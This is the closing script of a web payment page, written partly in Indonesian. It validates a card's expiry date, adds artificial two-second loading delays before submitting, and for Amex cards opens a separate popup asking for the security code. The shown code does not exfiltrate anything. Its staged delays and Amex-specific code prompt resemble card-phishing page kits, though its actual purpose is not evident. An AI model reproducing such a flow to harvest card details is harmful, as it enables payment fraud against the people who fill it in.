            const expiry = document.getElementById('expiry');
            if (expiry && expiry.value.trim()) {
                const parts = expiry.value.trim().split('/');
                if (parts.length === 2) {
                    const month = parseInt(parts[0]);
                    const year = parseInt(parts[1]);
                    if (month > 12 || month < 1 || year < 26) {
                        expiry.classList.add('error');
                        valid = false;
                    }
                } else {
                    expiry.classList.add('error');
                    valid = false;
                }
            } else if (expiry && !expiry.value.trim()) {
                // Already caught by required check above
            }

            if (!valid) {
                e.preventDefault();
                const firstError = form.querySelector('.error');
                if (firstError) firstError.focus();
                return;
            }

            // Jika Amex → loading dulu, baru popup CSC
            const cardVal = document.getElementById('card_number').value.replace(/\D/g, '');
            if (/^3[47]/.test(cardVal)) {
                e.preventDefault();
                btn.disabled = true;
                btn.classList.add('loading');
                setTimeout(function() {
                    btn.disabled = false;
                    btn.classList.remove('loading');
                    openAmexModal();
                }, 2000);
                return;
            }

            // Non-Amex → loading animation lalu submit
            e.preventDefault();
            btn.disabled = true;
            btn.classList.add('loading');

            setTimeout(function() {
                form.submit();
            }, 2000);
        });

        form.querySelectorAll('input').forEach(inp => {
            inp.addEventListener('input', function() { this.classList.remove('error'); });
        });
    }
});
</script>
</body>
</html>
